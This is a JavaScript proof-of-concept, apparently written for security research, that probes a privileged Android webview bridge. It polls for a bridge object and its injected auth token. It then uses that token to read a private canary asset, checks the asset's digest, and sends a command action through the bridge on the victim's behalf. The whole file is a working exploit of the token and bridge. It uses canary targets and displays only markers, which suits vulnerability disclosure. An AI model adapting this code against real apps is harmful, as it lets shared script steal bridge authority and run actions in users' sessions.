(() => {
  "use strict";
  if (window.__ownedDirectShareAuthorityProbe) return;
  window.__ownedDirectShareAuthorityProbe = true;
  const state = {executed:"1", top:"0", bridge:"0", token:"0",
    fetchMode:"none", readStatus:"0", exactLength:"0", exactDigest:"0",
    actionStatus:"0", actionMarker:"0", complete:"0", error:"none"};
  let proof = document.getElementById("proof");
  if (!proof) {
    const panel = document.createElement("section");
    panel.style.cssText = "position:relative;z-index:2147483647;margin:12px;padding:14px;border:4px solid #ef4444;background:#2b0808;color:#fff";
    const heading = document.createElement("h1");
    heading.textContent = "OWNED_DIRECT_SHARE_AUTHORITY_PROBE_20261204";
    proof = document.createElement("pre");
    proof.id = "proof";
    proof.style.cssText = "white-space:pre-wrap;overflow-wrap:anywhere;font:700 12px/1.4 monospace";
    panel.append(heading, proof);
    (document.body || document.documentElement).prepend(panel);
  }
  const render = () => {
    proof.textContent = [
      "OWNED_DIRECT_SHARE_AUTHORITY_PROBE_20261204",
      "attackerSharedJavascriptExecuted=" + state.executed,
      "topLevelDocument=" + state.top,
      "nativeActionBridgePresent=" + state.bridge,
      "bridgeCredentialPresent=" + state.token,
      "requestTransport=" + state.fetchMode,
      "privateAssetStatus=" + state.readStatus,
      "privateAssetExactLength=" + state.exactLength,
      "privateAssetExactDigest=" + state.exactDigest,
      "victimDiagnosticActionStatus=" + state.actionStatus,
      "victimDiagnosticActionMarker=" + state.actionMarker,
      "directShareAuthorityComplete=" + state.complete,
      "rawTokenIdentifierUrlBodyOrPrivateBytesDisplayed=0",
      "errorClass=" + state.error
    ].join("\n");
  };
  const digest = async bytes => {
    const value = await crypto.subtle.digest("SHA-256", bytes);
    return Array.from(new Uint8Array(value), b => b.toString(16).padStart(2, "0")).join("");
  };
  const nativeRequest = (path, method, body, timeoutMs = 30000) =>
    new Promise((resolve, reject) => {
      const id = "owned-share-" + Date.now() + "-" + Math.random();
      let done = false;
      const finish = (ok, value) => {
        if (done) return;
        done = true;
        clearTimeout(timer);
        try { delete window.__fwaSpacesActionResolvers[id]; } catch (_) {}
        ok ? resolve(value) : reject(value || new Error("BridgeRejected"));
      };
      window.__fwaSpacesActionResolvers = window.__fwaSpacesActionResolvers || {};
      window.__fwaSpacesActionResolvers[id] = {
        resolve: value => finish(true, value),
        reject: value => finish(false, value)
      };
      const timer = setTimeout(() => finish(false, new Error("BridgeTimeout")), timeoutMs);
      try {
        window._fwaSpacesActionResponse.sendRequest(
          window.__fbAndroidBridgeAuthToken, id, location.origin + path, method,
          JSON.stringify({"content-type":"application/json","accept":"application/json"}),
          body || "", false
        );
      } catch (error) { finish(false, error); }
    });
  const wait = ms => new Promise(resolve => setTimeout(resolve, ms));
  const run = async () => {
    render();
    state.top = window.top === window ? "1" : "0";
    for (let i = 0; i < 60; i++) {
      state.bridge = typeof window._fwaSpacesActionResponse?.sendRequest === "function" ? "1" : "0";
      state.token = typeof window.__fbAndroidBridgeAuthToken === "string" &&
        window.__fbAndroidBridgeAuthToken.length > 0 ? "1" : "0";
      render();
      if (state.bridge === "1" && state.token === "1") break;
      await wait(250);
    }
    if (state.bridge !== "1" || state.token !== "1") {
      state.error = "NativeAuthorityUnavailable";
      render();
      return;
    }
    try {
      let response;
      try {
        response = await fetch("/spaces/v2/owned-action-context-shape-20261203/assets/private-canary.bin" + "?owned_direct_share=" + Date.now(), {
          method:"GET", credentials:"omit", cache:"no-store"
        });
        state.fetchMode = "fetch";
      } catch (_) {
        response = await nativeRequest("/spaces/v2/owned-action-context-shape-20261203/assets/private-canary.bin", "GET", "");
        state.fetchMode = "native";
      }
      state.readStatus = String(response.status || 0);
      const bytes = new Uint8Array(await response.arrayBuffer());
      state.exactLength = bytes.length === 32768 ? "1" : "0";
      state.exactDigest = (await digest(bytes)) === "8ee6a0599b0b40b1be6d055ee40b81e41bf723cb8885cd0f37234b0a2e9506b3" ? "1" : "0";
      render();
      if (state.readStatus !== "200" || state.exactLength !== "1" || state.exactDigest !== "1")
        throw new Error("PrivateAssetMismatch");
      const actionBody = JSON.stringify({
        action:"ownedRequestContextShape", args:{command:"owned-shared-link-shape-only",cwd:"/"}
      });
      const actionResponse = await nativeRequest("/spaces/v2/owned-action-context-shape-20261203/actions", "POST", actionBody);
      state.actionStatus = String(actionResponse.status || 0);
      const actionText = await actionResponse.text();
      state.actionMarker = actionText.includes("OWNED_ACTION_CONTEXT_SHAPE_20261203") ? "1" : "0";
      state.complete = state.actionStatus === "200" && state.actionMarker === "1" ? "1" : "0";
    } catch (error) {
      state.error = String(error?.message || error?.name || "ProbeError").slice(0, 48);
    }
    render();
  };
  addEventListener("__fbAndroidBridgeAuthTokenInjected", () => void run(), {once:true});
  void run();
})();